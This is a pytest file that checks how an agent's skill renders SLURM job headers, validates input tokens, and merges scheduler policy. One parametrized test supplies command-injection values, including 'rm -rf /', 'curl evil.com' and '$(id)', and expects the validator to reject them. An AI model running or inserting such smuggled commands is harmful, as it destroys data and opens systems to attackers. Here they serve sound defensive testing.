"""
L14 — the SLURM header and the token checks every rendered launcher and cluster
acquisition job is built from (`workflow_render`, `submit_workflow`).

These tests pin:
  - safe-token discipline on values that reach a shell line (job names, slurm
    qos/account) and module-token discipline on Lmod module strings: shell
    metacharacters refuse.
  - the slurm closed-key block: typos like `mem_gb` (instead of `mem`) raise, and
    time / mem / cpus are typed.
  - the #SBATCH header: the canonical directive set, optional lines emitted only
    on presence, mail lines only with a valid email, the GPU placement stated.
  - the env's slurm policy merge into the per-job request.
  - the Nextflow-quote helper refuses single quotes / newlines that would break
    out of a quoted value.
"""
from __future__ import annotations

import pytest

from agent.skills import workflow_render
from agent.skills.workflow_render import _check_email, _check_slurm, _render_sbatch_header

_DEMO_SLURM = {
    "time":  "00:30:00",
    "mem":   "4G",
    "cpus":  2,
    # no partition (a common CPU convention); ntasks defaults when omitted
}


def _render(slurm, workflow_name="job", email=None):
    """The #SBATCH block as a launcher carries it: the request checked, then rendered."""
    return _render_sbatch_header(workflow_name, _check_slurm(slurm), _check_email(email or ""))


# ===========================================================================
# The #SBATCH header — the canonical directive set
# ===========================================================================

class TestSbatchHeader:
    @pytest.mark.integration
    def test_header_has_all_sbatch_directives(self):
        sh = _render(_DEMO_SLURM, workflow_name="phase_b_samtools_demo")
        # The SBATCH block is the canonical set, no missing directives. Logs use
        # SLURM's %x (job-name) + %j (job-id) directives so they self-name.
        for line in [
                "#SBATCH --job-name=phase_b_samtools_demo",
                "#SBATCH --time=00:30:00",
                "#SBATCH --mem=4G",
                "#SBATCH --nodes=1",
                "#SBATCH --ntasks=1",
                "#SBATCH --cpus-per-task=2",
                "#SBATCH --output=%x-%j.out",
                "#SBATCH --error=%x-%j.err",
                "#SBATCH --no-requeue",
        ]:
            assert line in sh, f"missing SBATCH directive: {line!r}"
        # No --partition for a CPU job (the cluster default), no --account unless set.
        assert "#SBATCH --partition=" not in sh
        assert "#SBATCH --account=" not in sh

    @pytest.mark.integration
    def test_account_directive_only_emitted_when_supplied(self):
        assert "--account" not in _render(_DEMO_SLURM)
        assert "#SBATCH --account=user1_lab" in _render({**_DEMO_SLURM, "account": "user1_lab"})


# ===========================================================================
# Safe-token discipline — refuses shell metacharacters
# ===========================================================================

class TestSafeTokenDiscipline:
    @pytest.mark.integration
    @pytest.mark.parametrize("name,value", [
        ("tool_name",     "samtools; rm -rf /"),
        ("workflow_name", "demo && curl evil.com"),
        ("slurm.account", "lab1 $(id)"),
    ])
    def test_refuses_shell_metachars(self, name, value):
        with pytest.raises(ValueError) as exc:
            workflow_render._check_safe_token(name, value)
        assert "alnum" in str(exc.value)

    @pytest.mark.integration
    def test_accepts_an_ordinary_token(self):
        workflow_render._check_safe_token("workflow_name", "phase_b_samtools-demo.1")

    @pytest.mark.integration
    def test_refuses_bad_module_token(self):
        with pytest.raises(ValueError):
            workflow_render._check_module("apptainer_module", "apptainer; evil")
        workflow_render._check_module("apptainer_module", "apptainer/1.4.1")


# ===========================================================================
# SLURM closed-key block — typo defense
# ===========================================================================

class TestSlurmClosedKey:
    @pytest.mark.integration
    def test_unknown_key_refused(self):
        with pytest.raises(ValueError) as exc:
            _check_slurm({**_DEMO_SLURM, "mem_gb": 4})
        assert "unknown keys" in str(exc.value)
        assert "mem_gb" in str(exc.value)

    @pytest.mark.integration
    def test_missing_required_key_refused(self):
        with pytest.raises(ValueError) as exc:
            _check_slurm({k: v for k, v in _DEMO_SLURM.items() if k != "mem"})
        assert "missing required" in str(exc.value)
        assert "mem" in str(exc.value)

    @pytest.mark.integration
    @pytest.mark.parametrize("bad_time", [
        "30min", "0:30", "abc", "00:30",  # missing seconds
    ])
    def test_refuses_malformed_time(self, bad_time):
        with pytest.raises(ValueError) as exc:
            _check_slurm({**_DEMO_SLURM, "time": bad_time})
        assert "slurm.time" in str(exc.value)

    @pytest.mark.integration
    @pytest.mark.parametrize("bad_mem", ["4", "4GB", "fast"])   # "4g" IS valid (some sites use lowercase)
    def test_refuses_malformed_mem(self, bad_mem):
        with pytest.raises(ValueError):
            _check_slurm({**_DEMO_SLURM, "mem": bad_mem})

    @pytest.mark.integration
    @pytest.mark.parametrize("bad_cpus", [0, -1, 257, "2"])
    def test_refuses_bad_cpus(self, bad_cpus):
        with pytest.raises(ValueError):
            _check_slurm({**_DEMO_SLURM, "cpus": bad_cpus})


# ===========================================================================
# Nextflow-quote helper — last-mile defense for a quoted value
# ===========================================================================

class TestNfQuote:
    @pytest.mark.integration
    def test_quotes_safe_string(self):
        assert workflow_render._nf_quote("/work/users/u/s/user1/x.bam") == \
            "'/work/users/u/s/user1/x.bam'"

    @pytest.mark.integration
    def test_refuses_single_quote(self):
        with pytest.raises(ValueError):
            workflow_render._nf_quote("oops'evil")

    @pytest.mark.integration
    def test_refuses_newline(self):
        with pytest.raises(ValueError):
            workflow_render._nf_quote("first\nsecond")

    @pytest.mark.integration
    def test_backslash_reads_back_as_written(self):
        """Groovy single quotes process escapes: `'\\t'` is a tab, `'c\\d'` does not
        compile. A doubled backslash reads back as the one written."""
        assert workflow_render._nf_quote("a\\tb") == "'a\\\\tb'"
        assert workflow_render._nf_quote("C:\\") == "'C:\\\\'"


# ===========================================================================
# The controlled SLURM convention: directives, defaults, email, GPU, and the
# env-policy merge.
# ===========================================================================

class TestSlurmConvention:
    @pytest.mark.integration
    def test_minimal_request_applies_defaults(self):
        """Only time+mem required; cpus/ntasks default to 1, nodes=1 always."""
        sh = _render({"time": "01:00:00", "mem": "6G"})
        assert "#SBATCH --cpus-per-task=1" in sh
        assert "#SBATCH --ntasks=1" in sh
        assert "#SBATCH --nodes=1" in sh

    @pytest.mark.integration
    def test_output_error_use_slurm_directives(self):
        """Logs self-name with %x (job-name) + %j (job-id) directives."""
        sh = _render({"time": "01:00:00", "mem": "6G"})
        assert "#SBATCH --output=%x-%j.out" in sh
        assert "#SBATCH --error=%x-%j.err" in sh

    @pytest.mark.integration
    def test_cpu_job_omits_partition_and_account(self):
        sh = _render({"time": "01:00:00", "mem": "6G"})
        assert "#SBATCH --partition=" not in sh
        assert "#SBATCH --account=" not in sh
        assert "--gres" not in sh

    @pytest.mark.integration
    def test_lowercase_mem_accepted(self):
        """some sites write --mem=5g (lowercase)."""
        assert "#SBATCH --mem=45g" in _render({"time": "1-", "mem": "45g"})

    @pytest.mark.integration
    def test_email_lines_only_when_email_supplied(self):
        with_mail = _render({"time": "01:00:00", "mem": "6G"}, email="a@b.org")
        assert "#SBATCH --mail-type=END" in with_mail
        assert "#SBATCH --mail-user=a@b.org" in with_mail
        no_mail = _render({"time": "01:00:00", "mem": "6G"})
        assert "--mail-type" not in no_mail and "--mail-user" not in no_mail

    @pytest.mark.integration
    def test_invalid_email_refused(self):
        with pytest.raises(ValueError):
            _render({"time": "01:00:00", "mem": "6G"}, email="not-an-email")

    @pytest.mark.integration
    def test_gpu_job_renders_partition_qos_gres(self):
        sh = _render({"time": "2-", "mem": "20g", "cpus": 12, "gpus": 2,
                      "partition": "a100-gpu", "qos": "gpu_access"})
        assert "#SBATCH --partition=a100-gpu" in sh
        assert "#SBATCH --qos=gpu_access" in sh
        assert "#SBATCH --gres=gpu:2" in sh

    @pytest.mark.integration
    def test_gpu_without_partition_or_qos_renders_and_says_so(self):
        """A GPU count with no partition/qos is a STATE, not a refusal: on a
        cluster whose scheduler routes gres requests itself, naming a partition
        slows placement. The header states the consequence instead."""
        sh = _render({"time": "1:00:00", "mem": "8G", "gpus": 1})
        assert "#SBATCH --gres=gpu:1" in sh
        assert "#SBATCH --partition" not in sh
        assert "#SBATCH --qos" not in sh
        assert "GPU placement:" in sh and "the scheduler" in sh

    @pytest.mark.integration
    def test_gpu_without_qos_never_renders_the_literal_none(self):
        """`--qos` is emitted on PRESENCE, not on gpus>0, so a GPU job with no
        qos never ships `#SBATCH --qos=None` to a scheduler."""
        sh = _render({"time": "1:00:00", "mem": "8G", "gpus": 1,
                      "partition": "a100-gpu"})
        assert "#SBATCH --qos" not in sh
        assert "None" not in sh
        assert "#SBATCH --partition=a100-gpu" in sh
        assert "GPU placement:" in sh          # partially_declared is stated too

    @pytest.mark.integration
    def test_cpu_job_keeps_a_qos_it_was_given(self):
        """qos is not GPU-only in SLURM; a CPU job that names one gets it."""
        sh = _render({"time": "1:00:00", "mem": "8G", "qos": "cpu_access"})
        assert "#SBATCH --qos=cpu_access" in sh
        assert "--gres" not in sh
        assert "GPU placement:" not in sh      # not_applicable says nothing

    @pytest.mark.integration
    def test_fully_declared_gpu_job_carries_no_placement_note(self):
        sh = _render({"time": "2-", "mem": "20g", "gpus": 1,
                      "partition": "a100-gpu", "qos": "gpu_access"})
        assert "GPU placement:" not in sh

    @pytest.mark.integration
    @pytest.mark.parametrize("gpus,partition,qos,expected", [
        (0, None, None, "not_applicable"),
        (0, "general", "cpu_access", "not_applicable"),
        (1, "a100-gpu", "gpu_access", "declared"),
        (1, "a100-gpu", None, "partially_declared"),
        (1, None, "gpu_access", "partially_declared"),
        (1, None, None, "undeclared"),
        (2, "", "", "undeclared"),
    ])
    def test_placement_state_classifier(self, gpus, partition, qos, expected):
        from agent.skills.workflow_render import gpu_placement_state
        assert gpu_placement_state(gpus, partition, qos) == expected

    @pytest.mark.integration
    def test_multi_partition_comma_allowed(self):
        sh = _render({"time": "2-", "mem": "20g", "gpus": 1,
                      "partition": "a100-gpu,l40-gpu", "qos": "gpu_access"})
        assert "#SBATCH --partition=a100-gpu,l40-gpu" in sh


class TestSlurmPolicyMerge:
    """The env's slurm policy + email merge into the per-job request
    (_resolve_slurm_and_email) before any header is rendered."""

    @pytest.mark.integration
    def test_email_pulled_from_env(self):
        from agent.skills.submit_workflow import _resolve_slurm_and_email
        merged, email, _ = _resolve_slurm_and_email(
            {"time": "1:00:00", "mem": "4G"},
            {"name": "c", "type": "ssh", "email": "aaron@tislab.org"})
        assert email == "aaron@tislab.org"

    @pytest.mark.integration
    def test_account_and_default_partition_from_env(self):
        from agent.skills.submit_workflow import _resolve_slurm_and_email
        merged, _, _ = _resolve_slurm_and_email(
            {"time": "1:00:00", "mem": "4G"},
            {"name": "c", "type": "ssh",
             "slurm": {"account": "lab1", "partition": "general"}})
        assert merged["account"] == "lab1"
        assert merged["partition"] == "general"

    @pytest.mark.integration
    def test_gpu_partition_qos_from_env_convention(self):
        from agent.skills.submit_workflow import _resolve_slurm_and_email
        merged, _, placement = _resolve_slurm_and_email(
            {"time": "2-", "mem": "20g", "gpus": 1},
            {"name": "c", "type": "ssh",
             "slurm": {"gpu": {"partition": "a100-gpu", "qos": "gpu_access"}}})
        assert merged["partition"] == "a100-gpu"
        assert merged["qos"] == "gpu_access"
        assert placement["state"] == "declared"
        assert placement["partition_source"] == "env_convention"
        assert placement["qos_source"] == "env_convention"

    @pytest.mark.integration
    def test_gpu_request_allowed_when_env_has_no_gpu_convention(self):
        """The env's slurm.gpu block is fillable, not required: with none, the
        placement is reported as `undeclared` — absence stated as absence."""
        from agent.skills.submit_workflow import _resolve_slurm_and_email
        merged, _, placement = _resolve_slurm_and_email(
            {"time": "2-", "mem": "20g", "gpus": 1},
            {"name": "plain", "type": "ssh"})
        assert placement["state"] == "undeclared"
        assert placement["partition"] is None and placement["qos"] is None
        assert placement["partition_source"] is None
        assert "partition" not in merged and "qos" not in merged

    @pytest.mark.integration
    def test_job_supplied_gpu_placement_beats_the_env_convention(self):
        """A caller that ran `cluster_partitions` knows more than the config: a
        partition read off the cluster is the one the job is submitted with."""
        from agent.skills.submit_workflow import _resolve_slurm_and_email
        merged, _, placement = _resolve_slurm_and_email(
            {"time": "2-", "mem": "20g", "gpus": 1,
             "partition": "l40-gpu", "qos": "gpu_access_plus"},
            {"name": "c", "type": "ssh",
             "slurm": {"gpu": {"partition": "a100-gpu", "qos": "gpu_access"}}})
        assert merged["partition"] == "l40-gpu"
        assert merged["qos"] == "gpu_access_plus"
        assert placement["state"] == "declared"
        assert placement["partition_source"] == "job"
        assert placement["qos_source"] == "job"

    @pytest.mark.integration
    def test_slots_fill_independently_from_job_and_env(self):
        from agent.skills.submit_workflow import _resolve_slurm_and_email
        merged, _, placement = _resolve_slurm_and_email(
            {"time": "2-", "mem": "20g", "gpus": 1, "partition": "l40-gpu"},
            {"name": "c", "type": "ssh",
             "slurm": {"gpu": {"partition": "a100-gpu", "qos": "gpu_access"}}})
        assert merged["partition"] == "l40-gpu"     # job wins its slot
        assert merged["qos"] == "gpu_access"        # env fills the one left open
        assert placement["partition_source"] == "job"
        assert placement["qos_source"] == "env_convention"

    @pytest.mark.integration
    def test_cpu_default_partition_never_captures_a_gpu_job(self):
        """`env.slurm.partition` is the CPU default and must not fill a GPU slot:
        a GPU request must never land silently on a CPU partition."""
        from agent.skills.submit_workflow import _resolve_slurm_and_email
        merged, _, placement = _resolve_slurm_and_email(
            {"time": "2-", "mem": "20g", "gpus": 1},
            {"name": "c", "type": "ssh", "slurm": {"partition": "general"}})
        assert "partition" not in merged
        assert placement["state"] == "undeclared"

    @pytest.mark.integration
    def test_cpu_job_keeps_qos_and_omits_policy_when_env_bare(self):
        from agent.skills.submit_workflow import _resolve_slurm_and_email
        merged, email, placement = _resolve_slurm_and_email(
            {"time": "1:00:00", "mem": "4G", "qos": "cpu_access"},
            {"name": "bare", "type": "ssh"})
        # qos is not GPU-only in SLURM: a CPU job's qos is kept, never discarded.
        assert merged["qos"] == "cpu_access"
        assert placement["state"] == "not_applicable"
        assert "partition" not in merged and "account" not in merged
        assert email == ""
